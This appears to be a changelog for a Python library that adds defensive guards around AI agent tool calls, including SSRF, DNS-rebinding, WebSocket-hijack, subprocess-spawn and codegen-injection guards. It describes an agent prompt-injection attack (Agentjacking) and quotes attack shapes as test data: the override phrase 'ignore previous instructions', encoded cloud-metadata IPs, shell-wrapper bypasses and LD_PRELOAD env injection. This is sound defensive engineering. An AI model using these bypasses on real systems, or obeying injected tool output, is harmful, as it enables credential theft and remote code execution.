## [0.8.33] - 2026-06-21 — "Tool-output trust-boundary guard (Agentjacking class)"

### Added

- **feat(policy): add tool-output trust-boundary guard for Agentjacking-class untrusted-output injection**

  Every existing Airlock layer guards the **input** side of the tool seam (the
  arguments a model sends into a tool). This adds the mirror: an opt-in,
  per-tool guard on the **output** side, for when a tool / MCP result flows back
  into the agent's context carrying attacker-controlled text shaped like
  instructions.

  Threat model — two reference cases:
  - **Agentjacking** (Tenet Security Threat Labs, disclosed 2026-06-12; Sentry
    mitigation 2026-06-18). **No CVE — it is a vulnerability class, not a single
    patchable bug.** A fake Sentry error event (injected via a public DSN) is
    fed to an AI coding agent by the Sentry MCP server; the agent runs the
    attacker's "resolution steps" (shell commands) with the developer's
    privileges. Explicit system-prompt instructions to distrust external data
    did **not** stop it in testing — which is why the defense belongs at the
    output trust boundary, in code.
  - **CVE-2026-42824 "SearchLeak"** (Microsoft 365 Copilot Enterprise, Varonis
    Threat Labs, disclosed 2026-06-15, CVSS critical): a Parameter-to-Prompt
    injection where model-facing output carries attacker markup that fires
    before the sanitizer — the same untrusted-output-as-instruction failure.

  - **`agent_airlock.tool_output_trust_guard.ToolOutputTrustGuard`** —
    `inspect(output)` scans a result for override directives ("ignore previous
    instructions"), imperative command directives ("run the following"), fenced
    shell commands (the Agentjacking "resolution steps" shape), and
    tool-call-shaped JSON (`tool`/`function` + `arguments`) smuggled inside
    diagnostic/error fields. `process(output)` returns `(safe_output, decision)`
    — in the **default STRICT** posture the output is always wrapped in a
    clearly-delimited untrusted-data envelope (a preamble telling the model to
    treat the enclosed text as data, never instructions), and flagged output
    additionally carries the matched signals. The guard **never executes**
    output and **never silently drops** it; flags are emitted as a structured
    `tool_output_trust_flagged` event (bridged to OpenTelemetry by the existing
    `audit_otel` exporter). New `ToolOutputTrustDecision` / `…Signal` /
    `…Verdict` / `…Error`, exported from the package root.
  - **`policy_presets.untrusted_tool_output_defaults(...)`** + the named
    **`UNTRUSTED_TOOL_OUTPUT`** preset constant — opt in per tool;
    `preset_id="untrusted_tool_output"`, `severity="high"`,
    `default_action="flag_and_envelope"`, `owasp="MCP08"`. The preset's
    `check(output)` is fail-safe (envelopes and returns; never raises).
    DIFF-COMPATIBLE with the existing preset shape.

  Tests (`tests/test_tool_output_trust_guard.py`, 18): the forged Agentjacking
  Sentry-error fixture is flagged (override + imperative + fenced-command
  signals) and enveloped with the payload preserved as data; tool-call-shaped
  JSON in a diagnostic field is flagged; a benign query result and benign prose
  ("query executed successfully", a JSON fenced block) are **not** flagged (no
  false positive); STRICT still envelopes un-flagged output while
  `envelope_only_when_flagged=True` passes it through; `raise_on_flag` blocks.
  Pydantic-only, zero-dep core.

---

## [0.8.32] - 2026-06-21 — "SafeURL IPv6-transition cloud-metadata SSRF (CVE-2026-48782)"

### Added

- **feat(safeurl): block IPv6-transition-form cloud-metadata SSRF (CVE-2026-48782)**

  Extends the existing `SafeURL` / `SafeURLValidator` cloud-metadata blocklist
  (motivated by CVE-2026-48782, CWE-918, an incomplete-fix follow-up to
  CVE-2026-46678) to canonicalize the host to its packed `ipaddress` form(s)
  **before** the blocklist comparison, so every alternate encoding of a
  metadata IP collapses to the same value instead of being compared as a raw
  string. Previously a metadata IP encoded as IPv4-mapped IPv6
  (`::ffff:169.254.169.254`), IPv4-compatible (`::169.254.169.254`), 6to4
  (`2002:a9fe:a9fe::`), Teredo, or a decimal / octal / hex integer
  (`2852039166` / `0xa9fea9fe` / `0251.0376.0251.0376`) slipped past the
  string blocklist while the HTTP client still reached the IMDS endpoint —
  exposing cloud IAM credentials. **Closes the IPv6-transition gap left by the
  upstream fix of CVE-2026-46678.**

  - New `agent_airlock.safe_types.metadata_ip_candidates(host)` helper returns
    every canonical IP a hostname could resolve to — the literal address plus
    the embedded IPv4 of each IPv6-transition form (IPv4-mapped via
    `.ipv4_mapped`, 6to4 via `.sixtofour`, Teredo via `.teredo[1]`,
    IPv4-compatible via the `::/96` low-32 bits) plus decimal/octal/hex
    integer IPv4 via `socket.inet_aton`. The validator blocks the request if
    any candidate is in the canonical metadata-IP set (AWS/GCP/Azure
    `169.254.169.254` / `169.254.169.253`, AWS IPv6 `fd00:ec2::254`, Alibaba
    `100.100.100.200`). Added the Alibaba / generic metadata hostnames to the
    string blocklist.
  - **Additive only** — the public `SafeURL` signature is unchanged, and the
    canonical check lives inside the default-on `block_metadata_urls=True`
    branch, so every `SafeURLValidator`, the `SafeURL` / `SafeURLAllowHttp`
    Pydantic types, and presets that use them (e.g.
    `mobile_mcp_intent_guard_2026_05`) inherit it under deny-by-default with no
    wiring change. `metadata_ip_candidates` re-exported from the package root.

  Tests (`tests/cves/test_cve_2026_48782_safeurl_ipv6_metadata.py`, 23): a
  parametrized set of all the IPv6-transition / integer-encoded metadata-IP
  bypass vectors (each MUST be rejected), the GCP/Alibaba metadata hostnames,
  metadata blocked even when `block_private_ips=False`, a regression that
  legitimate public IPv6 hosts (Cloudflare / Google / Quad9 DNS) still pass,
  and direct coverage of the `metadata_ip_candidates` normalizer. Pydantic-only
  core, no new runtime deps.

---

## [0.8.31] - 2026-06-21 — "MCP loopback session-spawn exec-resolution guard (CVE-2026-53820)"

### Added

- **Add runtime preset for CVE-2026-53820 (OpenClaw exec-denylist bypass at MCP loopback session-spawn)**

  OpenClaw < 2026.5.12 (exec-denylist bypass, CVSS 6.9, CWE-693 Protection
  Mechanism Failure): the bundled MCP loopback session-spawn path let an
  authenticated caller reach a denylisted command because the **surface**
  command checked against the exec restriction differs from the **effective**
  command actually spawned — a name that passes the surface check resolves, via
  an alias / wrapper binary (`env` / `sudo` / `timeout` / `nice` / …) / shell,
  to a denied executable. The restriction is bypassed at the spawn boundary,
  not at config time.

  - **`agent_airlock.mcp_spec.loopback_spawn_guard.LoopbackSessionSpawnGuard`**
    re-resolves the effective program immediately before spawn —
    `check_spawn(command)` takes an argv list or a shell string, unwraps
    operator/bundle `aliases` and wrapper binaries
    (`DEFAULT_WRAPPER_COMMANDS`: `env` / `sudo` / `doas` / `nice` / `nohup` /
    `timeout` / `setsid` / `stdbuf` / `xargs` / `ionice` / `chrt` / `command` /
    `proot`) to the effective program, then re-checks it deny-by-default: a
    resolved program on `denied_commands` (defaults to a shell set) is refused,
    and any resolved program not in `allowed_commands` is refused. Shells are
    treated as terminal (a `bash -c '<denied>'` resolves to `bash`, never
    unwrapped to its script). The full unwrap is reported on
    `decision.resolution_chain` so the "effective ≠ surface" bypass is
    auditable. The guard never spawns anything — name resolution only.
  - New `LoopbackSpawnDecision` / `LoopbackSpawnVerdict` /
    `LoopbackSessionSpawnError`, exported from the package root.
  - **`policy_presets.openclaw_cve_2026_53820_defaults(allowed_commands=…, aliases=…, denied_commands=…)`**
    — granular CVE-pinned preset (existing presets unchanged), canonical
    `preset_id="openclaw_cve_2026_53820_loopback_spawn_guard"` /
    `severity="high"` / `default_action="deny"` / `owasp="MCP05"` /
    `cwe=("CWE-693",)` / `cves=("CVE-2026-53820",)`, with `guard` + a
    `check(command)` callable that raises `LoopbackSessionSpawnError` on a
    refused spawn. DIFF-COMPATIBLE with the existing `*_defaults()` preset
    shape.

  Tests (`tests/cves/test_cve_2026_53820_loopback_spawn.py`, 22): the brief's
  headline case (an allow-listed surface command that resolves to a denied
  shell is blocked, with the resolution chain proving effective ≠ surface),
  wrapper vectors (`env` / `timeout` / `sudo` / `nice` / `nohup` / chained
  wrappers, and a shell-string spawn), legitimate spawns passing (direct,
  alias→allowed, wrapper→allowed, path-qualified by basename), deny-by-default
  (unknown / empty allow-list / empty command), bounded alias-cycle handling,
  `enforce` raising, the bare-str footgun guard, and preset metadata.
  Pydantic-only core, no new runtime deps.

---

## [0.8.30] - 2026-06-21 — "MCP Origin/Host DNS-rebinding guard (CVE-2026-11624)"

### Added

- **Add Origin/Host DNS-rebinding guard for MCP HTTP transports (CVE-2026-11624, CWE-346)**

  Deny-by-default Origin/Host validation for MCP servers on an HTTP / SSE /
  streamable-HTTP transport. Google MCP Toolbox for Databases < 0.25.0
  (CWE-346 Origin Validation Error, CVSS 9.4) served a local HTTP transport
  that **did not validate the `Origin` or `Host` header**, so a browser the
  developer visits can DNS-rebind to `127.0.0.1` and script MCP tool calls at
  the local server (file reads, command execution, database access). Fixed
  upstream in 0.25.0 with a new `--allowed-hosts` flag alongside
  `--allowed-origins`, warning when either is left at the `*` wildcard; the MCP
  spec likewise directs servers to validate `Origin` on all incoming
  connections.

  - **`agent_airlock.mcp_spec.mcp_origin_host_guard.McpOriginHostGuard`**
    validates the inbound `Host` (always present on HTTP/1.1) and `Origin`
    (when present — a browser always sends one) against explicit
    `allowed_origins` / `allowed_hosts` allow-lists. With none configured it
    falls back to **loopback-only** (`localhost` / `127.0.0.0/8` / `::1`); a
    `*` wildcard allows all. Either weakened posture (unset → loopback-only, or
    `*` → disabled) records a startup warning on `guard.startup_warnings` and
    via the logger, mirroring the upstream "warn on `*`" behaviour. A
    non-browser client with no `Origin` is judged on `Host` alone. stdio
    transports have no Origin and are out of scope. The guard never opens a
    socket — header inspection only.
  - New `McpOriginHostDecision` / `McpOriginHostVerdict` /
    `McpOriginHostRebindingError`, exported from the package root.
  - **`policy_presets.mcp_origin_host_guard_defaults(allowed_origins=…, allowed_hosts=…)`**
    — canonical `preset_id="mcp_origin_host_guard"` / `severity="critical"` /
    `default_action="deny"` / `owasp="MCP07"` / `cwe=("CWE-346",)` /
    `cves=("CVE-2026-11624",)`, with `guard` + a `check(headers)` callable that
    raises `McpOriginHostRebindingError` on a refused request. DIFF-COMPATIBLE
    with the existing `*_guard_defaults()` preset shape.

  Tests (`tests/cves/test_cve_2026_11624_mcp_origin_host.py`, 16): a forged
  `Host`/`Origin` denied (incl. the canonical rebinding shape), allow-listed +
  loopback (host/origin, IPv6 `[::1]`) passing, no-Origin client judged on
  Host, case-insensitive header lookup, the startup warning firing on unset
  and on `*` (and not on an explicit allow-list, and only on the unset axis),
  the bare-str footgun guard, and preset metadata. Pydantic-only core, no new
  runtime deps.

---

## [0.8.29] - 2026-06-21 — "SSRF egress guard (CVE-2026-47390)"

### Added

- **feat(guard): deny-by-default SSRF egress guard for the alternate-encoding / rebinding bypass class (CVE-2026-47390)**

  Motivated by the SSRF-protection-bypass class behind **CVE-2026-47390**
  (CWE-918, OWASP **ASI02**): an agent egress filter that validates the
  *literal hostname string* of an outbound URL — instead of the **resolved
  IP** — is trivially bypassed. A target can encode a loopback / link-local /
  cloud-metadata address in a form `ipaddress.ip_address` rejects (so a
  string check waves it through) but `socket.inet_aton` / the HTTP client /
  the kernel resolve straight back to an internal address — or hide behind a
  public hostname whose DNS record points inward (rebinding).

  - **`agent_airlock.ssrf_egress_guard.SSRFEgressGuard`** runs on every
    tool-call argument that resolves to a URL/host. It reduces each target to
    its canonical IP(s) — decoding `127.1` / decimal `2130706433` / octal
    `0177.0.0.1` / hex `0x7f000001` / `0.0.0.0` and IPv6 `::1` /
    `::ffff:127.0.0.1` / `0:0:0:0:0:0:0:1`, **and resolving hostnames via DNS
    at check time** so a rebind to loopback/metadata is caught at connect
    time, not just at parse time — and **fails closed** on any loopback,
    link-local (incl. `169.254.169.254` IMDS), cloud-metadata, unspecified
    (`0.0.0.0`/`::`), or RFC1918 private range (10/8, 172.16/12, 192.168/16)
    not on `allow_internal_hosts`. An unresolvable host is refused by default.
    Composes with the v0.5.5 `network.is_blocked_ipv6_range` set (IPv4-mapped
    / NAT64 / 6to4 / ULA / documentation) so the IPv6 coverage stays
    single-sourced. The guard never opens a socket.
  - **3-line `explain` audit trace** on every denial — `rule=<verdict>`,
    `resolved_ip=<ip> (from host …)`, `encoding=<hex_ipv4|decimal_ipv4|…|dns>`
    — surfaced on the decision and on `SSRFEgressBlocked`.
  - New `SSRFEgressDecision` / `SSRFEgressVerdict` / `SSRFEgressBlocked`,
    exported from the package root.
  - **`policy_presets.ssrf_egress_guard_defaults(allow_internal_hosts=…)`** —
    the STANDARD egress posture (enable by default on any network-capable
    agent), canonical `preset_id="ssrf_egress_guard"` / `severity="high"` /
    `default_action="deny"` / `owasp="ASI02"` / `cwe=("CWE-918",)` /
    `cves=("CVE-2026-47390",)`, with `guard` + a `check(url)` raiser.
    DIFF-COMPATIBLE with the existing `*_guard_defaults()` preset shape.

  Tests (`tests/cves/test_cve_2026_47390_ssrf_egress.py`, 34): **each**
  alternate-loopback encoding denied (short / decimal / octal / hex /
  unspecified / IPv6 loopback / IPv4-mapped), link-local + IMDS + ULA +
  fe80::/10 denied, RFC1918 denied-by-default with an allow-listed internal
  host passing (and not leaking to siblings), DNS-rebinding (resolved loopback
  / metadata denied; resolved public allowed), fail-closed on unresolvable
  (and the opt-out), the 3-line explain trace, nested-arg scan, `enforce`
  raising, the bare-str footgun guard, and preset metadata. Pydantic-only
  core, no new runtime deps.

---

## [0.8.28] - 2026-06-21 — "Cross-origin WebSocket-hijack guard (CVE-2026-44211)"

### Added

- **feat(guard): cross-origin WebSocket-hijack guard for CVE-2026-44211 (Cline Kanban)**

  Deny-by-default guard for the Cline Kanban cross-origin WebSocket-hijack
  class (npm `kanban` < 2.13.0, CVSS 9.7, **CWE-1385** Missing Origin
  Validation in WebSockets + **CWE-306** Missing Authentication, OWASP
  **ASI05**). Cline runs a control WebSocket server on `127.0.0.1:3484` that
  accepts every upgrade **without validating the `Origin` header**; since
  browsers do not apply same-origin/CORS to `ws://`, any website the
  developer visits can drive the agent — leak workspace data, inject prompts
  into the agent terminal (RCE), or kill tasks. Binding to loopback is **not**
  a mitigation. Fixed upstream in 2.13.0.

  - **`agent_airlock.mcp_spec.ws_origin_guard.WebSocketOriginGuard`** with two
    surfaces: `audit_endpoint(host=…, port=…, origin_allowlist_enforced=…)`
    flags an agent-exposed control endpoint that enforces no `Origin`
    allow-list (the misconfiguration); `check_upgrade(origin)` /
    `enforce_upgrade(origin)` / `wrap_handler(handler)` form a runtime gate
    that rejects a WebSocket upgrade whose `Origin` is missing or outside an
    explicit allow-list (empty allow-list = deny all). `wrap_handler` wraps a
    sync **or** async upgrade handler and rejects before it runs; `Origin`
    comparison is case-insensitive on scheme/host with the port preserved.
    The guard never opens a socket — descriptor / single-`Origin` inspection
    only, so it carries no listening surface of its own.
  - New `WebSocketOriginDecision` / `WebSocketOriginVerdict` /
    `WebSocketOriginHijackError`, exported from the package root next to the
    other v0.8.x guard families.
  - **`policy_presets.cline_cve_2026_44211_defaults(allowed_origins=…)`** —
    canonical `preset_id="ws_origin_hijack_guard"` / `severity="critical"` /
    `default_action="deny"` / `owasp="ASI05"` / `cwe=("CWE-1385","CWE-306")` /
    `cves=("CVE-2026-44211",)`, with `guard` + a `check(origin)` callable that
    raises `WebSocketOriginHijackError` on a rejected upgrade. DIFF-COMPATIBLE
    with the existing `*_guard_defaults()` preset shape — no new preset
    contract invented.

  Tests (`tests/cves/test_cve_2026_44211_ws_origin.py`, 17): the brief's
  no-Origin-validation case (forged-Origin upgrade rejected, allow-listed
  Origin passes), the static exposure audit, the sync + async runtime
  wrapper (handler does not run on a forged Origin; ASGI-scope Origin
  extraction), missing-Origin rejection, empty-allow-list deny-all, the
  bare-str allow-list footgun guard, and the preset metadata. Pydantic-only
  core, no new runtime deps.

---

## [0.8.27] - 2026-06-21 — "Version self-report fix"

### Fixed

- **fix(version): self-report the real version + lockstep regression guard**

  The 0.8.26 release bumped `pyproject.toml` but not
  `agent_airlock.__version__`, so the published 0.8.26 wheel reported
  `import agent_airlock; agent_airlock.__version__ == "0.8.25"`. Both are now
  pinned to `0.8.27`, and a new regression test
  (`tests/test_version_consistency.py`) asserts `__version__` equals
  `pyproject.toml` `[project].version` — a future one-sided bump fails CI here
  instead of shipping a wheel that lies about its own version. No runtime
  behavior change.

---

## [0.8.26] - 2026-06-13 — "Balance-aware codegen break-out + public guard benchmark"

### Fixed

- **fix(codegen-guard): treat balanced structured literals as benign data**

  `CodegenDelimiterInjectionGuard`'s quote-break-out check fired on any closing
  quote + bracket/separator, over-blocking legitimate code-like argument values:
  dict access (`data['key']`), embedded JSON (`{"a": "b", "c": "d"}`), and lists
  (`["x", "y"]`). It is now **balance-aware** — a break-out token *inside* an open
  `(` / `[` / `{` region (a complete subscript / call / object / array literal)
  is treated as benign structured data; a top-level (bracket-depth-zero) fragment
  with no enclosing opener — the real CVE-2026-11393 break-out shape — still
  denies. Triple-quote and raw-newline detection are unchanged. Defense-in-depth
  is preserved: actual code sinks (`eval` / `exec` / `__import__`) are caught by
  the eval-RCE guards, so balancing brackets cannot slip an RCE past the suite.
  The benchmark's false-positive rate on code-like benign inputs dropped from
  13.3% to 0% as a result.

### Added

- **feat(bench): reproducible guard-suite benchmark + `make benchmark`**

  `scripts/generate_benchmark.py` runs the full guard suite (block-iff-any) over a
  deterministic, OWASP-tagged corpus
  (`tests/cves/corpora/airlock_guard_benchmark_2026_06_13.json`) and writes
  `BENCHMARK.md` with honest **detection** *and* **false-positive** rates.
  `make benchmark` regenerates it; `python3 scripts/generate_benchmark.py --check`
  is a drift gate. Current result: **100% detection (21/21), 0% false-positives
  (0/17)**. It is a *self-corpus* — a coverage / regression baseline, not a
  competitive or adaptive-attacker (ASR) result.

### Changed

- **docs: reposition README hero + package description** around the differentiated
  wedge — in-process, per-argument tool-call validation (ghost-argument stripping,
  strict Pydantic, self-healing retries) — away from the crowded "firewall for AI
  agents" framing. `BENCHMARK.md` is linked from the README nav.

---

## [0.8.25] - 2026-06-13 — "Fail-closed terminal-claim guard (Goal-Autopilot)"

### Added

- **feat(guard): no_false_success terminal-claim guard (Goal-Autopilot 2606.11688)**

  A fail-closed guard that rejects an agent's terminal/`done` claim unless a
  named, falsifiable check actually executed and passed in this run. Anchored
  on Goal-Autopilot ([arXiv:2606.11688](https://arxiv.org/abs/2606.11688)),
  whose No-False-Success floor admits no terminal claim whose falsifiable gate
  did not execute and pass, degrading worst-case to an *honest stall, never a
  fabricated success*.

  - **`agent_airlock.done_receipt_guard.DoneReceiptGuard`** (stdlib-only —
    `secrets`/`hmac`/`time`, no new runtime dependency): holds a registry of
    falsifiable checks keyed by claim. `run(claim)` executes a check and records
    a receipt stamped with the guard's per-run token; `check_done(claim)` admits
    the terminal claim only if a receipt exists, was executed THIS run, and
    passed. Verdicts: `ALLOW`, `STALL_NO_RECEIPT`, `STALL_CHECK_FAILED`,
    `STALL_FORGED_RECEIPT`, `STALL_UNKNOWN_CLAIM`. Every stall is
    `recoverable=True` (run the named check and retry, don't abort). Forgery
    resistance is structural: a receipt that is merely present — hand-built
    (`executed=False`), or replayed from another run (foreign token) — is
    rejected; only a receipt the guard stamped by executing the check this run
    is trusted. A check that raises counts as a fail, not a crash.
  - **`policy_presets.no_false_success_defaults(checks, *, run_token=None)`** —
    canonical `preset_id="no_false_success"` / `severity="high"` /
    `default_action="deny"` / `owasp="ASI06"` dict + a pre-built `guard` and a
    `check(claim)` callable that raises `NoFalseSuccessStall` (carrying the
    decision + `recoverable`) on a fail-closed stall. Diff-compatible with the
    existing preset-registration shape — a new preset, not a breaking change.
  - **Opt-in per agent** — `AirlockConfig.require_done_receipt` (OFF by default
    for backward compat; settable via constructor or `require_done_receipt =
    true` under `[airlock]` in `airlock.toml`).

  Tests (`tests/test_done_receipt_guard.py`, 20): a terminal claim with a
  passing receipt is allowed; no receipt / a non-executed check / a failed check
  / an unknown claim fail-closed to a recoverable stall; a forged receipt
  (present but never executed) and a replayed cross-run receipt are rejected.

---

## [0.8.24] - 2026-06-13 — "Skill-resistant trace redaction + per-tenant watermark (RedAct-style)"

### Added — Trace-redaction guard + per-tenant behavioural watermark (v0.8.24)

An agent's emitted trace/receipt is an extraction surface: recorded tuned
thresholds, tool-call args, and recovered intermediate formulas/strategies
hand a competitor the *recipe*, while a verifier needs only the *evidence*
(the gate ran / the policy fired / pass-fail). This adds the RedAct-style
answer — redact the recipe at the non-local sink and watermark what leaks.

- **`agent_airlock.trace_redaction`** (stdlib-only — `hashlib`/`hmac`/`json`,
  no new runtime dependency):
  - `TraceRedactionPolicy` — opt-in, **OFF by default** (existing deployments
    byte-for-byte unchanged), **ON under `STRICT_POLICY`**. Composes with the
    existing `SecurityPolicy` pipeline as an additive optional field
    (`SecurityPolicy.trace_redaction`).
  - `trace_redact(trace, policy)` — (a) **localizes** protected fields with a
    configurable field-classifier (tuned thresholds, tool-call args, recovered
    formulas/strategies; default substring table + optional custom
    `classifier`), (b) **rewrites** them to a verifier-evidence stub that keeps
    a pass/fail bit but drops the recipe, preserving verifier-critical fields
    (`blocked` / `block_reason` / `policy_id` / `verdict` / `passed` / ...)
    verbatim, and (c) embeds a **per-tenant behavioural watermark** — a keyed
    HMAC binding the watermark-free payload to the tenant — so a leaked trace
    is provably yours. Returns a `RedactionReport` (localized / rewritten /
    preserved + the watermark token).
  - `verify_watermark(trace, policy)` — cryptographic detection (constant-time
    HMAC compare): a genuine watermark detects deterministically (high
    true-detection); an unrelated trace, wrong tenant, wrong key, or tampered
    trace does not (low false-alarm). Returns a `WatermarkVerdict`.
- **Emit path** — `OTelAuditExporter` gains an opt-in `redaction_policy`; the
  OTel collector is a non-local sink, so when the policy is enabled the record
  is run through `trace_redact` before any span attribute leaves the process,
  and the watermark token + `airlock.trace_redacted` are attached. The local
  JSON-Lines audit keeps full fidelity.
- **CLI** — `python -m agent_airlock.cli.trace verify-watermark <trace.json>`
  (`--tenant` / `--secret` / `$AIRLOCK_TRACE_SECRET`) detects the watermark;
  `--redaction-report` prints what was localized / rewritten / preserved.

Design is a RedAct-style composition of published behavioural-watermarking
work — [Agent Guide (arXiv:2504.05871)](https://arxiv.org/abs/2504.05871),
[CoTGuard (arXiv:2505.19405)](https://arxiv.org/abs/2505.19405),
[Distilling the Thought (arXiv:2601.05144)](https://arxiv.org/abs/2601.05144);
agent-airlock does not reproduce any paper's benchmark. Tests
(`tests/test_trace_redaction.py`, 23) pin: a tuned threshold that leaks
pre-redaction does NOT leak post-redaction while the verifier-evidence field
survives; the watermark round-trips and resists wrong-tenant / wrong-key /
tampered / unwatermarked false alarms; OFF-by-default + ON-under-STRICT.

---

## [0.8.23] - 2026-06-11 — "Spawn-time MCP config pin (CVE-2026-30615 zero-click)"

### Added — `mcp_config_pin` spawn-time STDIO config pin (v0.8.23)

Extends the v0.5.7 CVE-2026-30615 (Windsurf zero-click) defence rather than
duplicating it. The existing `windsurf_cve_2026_30615_defaults` /
`audit_config_diff` guard works on the **config-file write path** (it diffs
`mcp.json` bytes and refuses unsigned/mutated entries). This adds the
complementary **spawn-time** half — for the cases a config-file diff can't
see (an env override, in-memory resolution, or a launcher injecting the
config).

- **`agent_airlock.mcp_spec.zero_click_config_guard.McpConfigPinSet`** — at
  invocation time, fingerprints the **resolved** STDIO spawn config and
  refuses anything that does not match an operator-pinned known-good
  fingerprint, **fail-closed (raises `McpConfigPinViolation`, never warns)**.
  The fingerprint covers `{name, command, args, env-keys}` — env *values*
  are intentionally excluded (they rotate; the *keys* are what an injection
  adds, e.g. a new `LD_PRELOAD`). Two failure modes both raise and emit an
  audit event on the existing structlog + JSON-Lines (`get_audit_logger`)
  channels:
  - **injected** — a server name not in the pin set (`reason="unpinned"`);
  - **mutated** — a pinned server whose `command` / `args` / `env`-keys
    changed between registration and spawn (`reason="mutated"`).
  Helpers: `fingerprint_mcp_server(...)`, `McpServerPin`,
  `McpConfigPinSet.from_manifest(...)`.
- **`policy_presets.mcp_config_pin(manifest, *, audit_path=None)`** — builds
  the pin set from a known-good manifest and returns a dict with `pin_set`,
  a `check(server_config)` callable, `pinned_names`, `cves=("CVE-2026-30615",)`,
  and `owasp="ASI04"`. Diff-compatible with the existing STDIO/manifest
  surface — a new preset, not a new top-level API.

Regression suite: `tests/cves/test_cve_2026_30615_mcp_config_pin.py` (12
tests) simulates an injected/mutated STDIO MCP server config and asserts the
guard raises fail-closed (tagged CVE-2026-30615), plus env-value-rotation is
allowed, env-key injection is caught, the JSON-Lines audit record is written,
and the fingerprint is argv-order-sensitive / env-key-order-stable.
Pydantic-only core, **no new runtime dependency**.

Primary source: [NVD CVE-2026-30615](https://nvd.nist.gov/vuln/detail/CVE-2026-30615).

---

## [0.8.22] - 2026-06-11 — "MCP-bridge subprocess command/args/env guard (CVE-2026-42271, CISA KEV)"

### Added — MCP-bridge subprocess-arg injection guard (v0.8.22)

Defensive control for **CVE-2026-42271** (LiteLLM 1.74.2–1.83.6, CVSS
8.7, CWE-78, **added to the CISA Known Exploited Vulnerabilities catalog
on 2026-06-09 — confirmed active exploitation in the wild**): the MCP
server preview endpoints `POST /mcp-rest/test/connection` and
`POST /mcp-rest/test/tools/list` accepted a full MCP server configuration
(stdio-transport `command` / `args` / `env`) in the request body and
spawned it as a subprocess on the proxy host with the proxy's privileges
and **no validation or sandboxing** — any authenticated low-privilege API
key reached arbitrary command execution; chained with CVE-2026-48710
(Starlette Host-header bypass) it becomes unauthenticated RCE. Fixed in
LiteLLM 1.83.7.

- **`agent_airlock.mcp_spec.subprocess_arg_guard.McpSubprocessArgInjectionGuard`**
  — a reusable, CVE-agnostic, **deny-by-default** gate. `evaluate(config)`
  treats a model-/request-controlled MCP-bridge config as untrusted and
  refuses it when it carries spawn-shaped fields (`command` / `cmd` /
  `args` / `argv` / `env`) unless the resolved program (command/cmd, else
  `argv[0]`/`args[0]`, matched by basename or absolute path) is on an
  operator-declared `allowed_commands` allowlist of explicitly-safe
  *static* commands. An empty allowlist (the default) denies every
  spawn-shaped config. An `env` mapping carrying a code-loading variable
  (`LD_PRELOAD` / `LD_LIBRARY_PATH` / `PATH` / `PYTHONPATH` /
  `NODE_OPTIONS` / `BASH_ENV` / ...) is refused regardless of the
  command, since those turn even an allowlisted binary into an execution
  primitive. A config with **no** spawn-shaped fields (a plain data
  argument) passes — this guard gates the spawn surface only. It **never
  spawns anything** — config inspection only. Exposes the standard
  decision family (`McpSubprocessArgDecision.allowed` + a stable verdict
  enum) and carries the advisory / CVE reference in its `fix_hints`;
  `McpSubprocessArgInjectionError` is the raise-form.
- **`policy_presets.mcp_subprocess_arg_injection_guard_defaults(allowed_commands=...)`**
  — wires the guard with the CVE advisory metadata + a `check(config)`
  convenience callable. Canonical `preset_id` /
  `severity="high"` / `default_action="deny"` / `owasp="ASI05"` /
  `cves=("CVE-2026-42271",)` dict, plus a `cisa_kev=True` flag;
  discoverable via `policy_presets.list_active()`. OWASP **ASI05
  Unexpected Code Execution (RCE)** (also MCP05 Command Injection);
  composes one layer above the v0.7.6 `StdioCommandInjectionGuard` (which
  scans an *allowed* argv for shell metachars) — this guard decides
  whether the command may spawn at all.

Pydantic-only core, **no new runtime dependency**. Regression suite:
`tests/cves/test_cve_2026_42271_mcp_subprocess_arg.py` (18 tests) pins the
brief's three core cases (`command="/bin/sh -c ..."` reaching a spawn
blocked, static allowlisted command passes, non-spawn data arg passes)
plus `args`/`argv` program resolution, the `env` code-loading-var vector,
deny-by-default, and preset wiring (including the CISA-KEV flag).

Primary sources: [CISA KEV](https://www.cisa.gov/known-exploited-vulnerabilities-catalog?field_cve=CVE-2026-42271),
[The Hacker News](https://thehackernews.com/2026/06/litellm-flaw-cve-2026-42271-exploited.html).

---

## [0.8.21] - 2026-06-09 — "Codegen triple-quote / delimiter break-out guard (CVE-2026-11393)"

### Added — Codegen string-delimiter-injection guard (v0.8.21)

Defensive control for **CVE-2026-11393** (AWS AgentCore CLI < 0.14.2,
CVSS 9, CWE-94, published 2026-06-08): the CLI generates Python source by
interpolating a model-/user-controlled `collaborationInstruction` into a
code string **without neutralising triple-quote characters**, so a
crafted instruction containing `"""` closes the generated literal and
injects statements that execute when another account user imports the
agent — RCE on the AgentCore Runtime (inheriting the agent's IAM role)
and the importer's machine. Patched upstream in 0.14.2.

- **`agent_airlock.mcp_spec.codegen_delimiter_guard.CodegenDelimiterInjectionGuard`**
  — a reusable, CVE-agnostic, **deny-by-default** gate on arguments that
  flow toward a code-generation / template-render / `exec` / `eval`
  sink. `evaluate(args)` accepts a candidate string or a mapping (values
  may nest dicts / lists) and recursively scans for string-delimiter
  break-out tokens:
  - **triple-quote** delimiters (`"""` / `'''`) — the CVE-2026-11393
    primitive,
  - **quote break-out** tokens (a closing quote followed by a statement
    separator / continuation: `");`, `')`, `" +`, `']`, ...),
  - **raw newlines** bound for a single-line code string (toggle via
    `check_newline`).
  Any token denies **unless** the argument's field name is on an
  operator-declared `allowed_literal_fields` allowlist of explicitly safe
  literal contexts. The guard **never generates or executes code** — it
  token-matches the break-out delimiters and refuses, so it carries no
  execution risk itself. Exposes the standard decision family
  (`CodegenDelimiterDecision.allowed` + a stable verdict enum) and
  carries the advisory / CVE reference in its `fix_hints`;
  `CodegenDelimiterInjectionError` is the raise-form.
- **`policy_presets.codegen_delimiter_injection_guard_defaults(allowed_literal_fields=..., check_newline=...)`**
  — wires the guard with the CVE advisory metadata + a `check(args)`
  convenience callable. Canonical `preset_id` /
  `severity="critical"` / `default_action="deny"` / `owasp="ASI05"` /
  `cves=("CVE-2026-11393",)` dict; discoverable via
  `policy_presets.list_active()`. OWASP **ASI05 Unexpected Code Execution
  (RCE)**; composes one layer above the v0.8.0
  `EvalRCEGuard` (which gates the sink itself).

Pydantic-only core, **no new runtime dependency**. Regression suite:
`tests/cves/test_cve_2026_11393_codegen_delimiter.py` (19 tests) pins the
brief's three core cases (`"""` break-out blocked, clean arg passes,
allowlisted literal context passes) plus the other break-out forms,
nested mapping/list scanning, per-field allowlisting, and preset wiring.

Primary sources: [The Hacker Wire](https://www.thehackerwire.com/agentcore-cli-rce-via-triple-quote-neutralization-bypass-cve-2026-11393/),
[CWE-94](https://cwe.mitre.org/data/definitions/94.html).

---

## [0.8.20] - 2026-06-08 — "MCP server-URL env-interpolation secret-leak guard (CVE-2026-32625)"

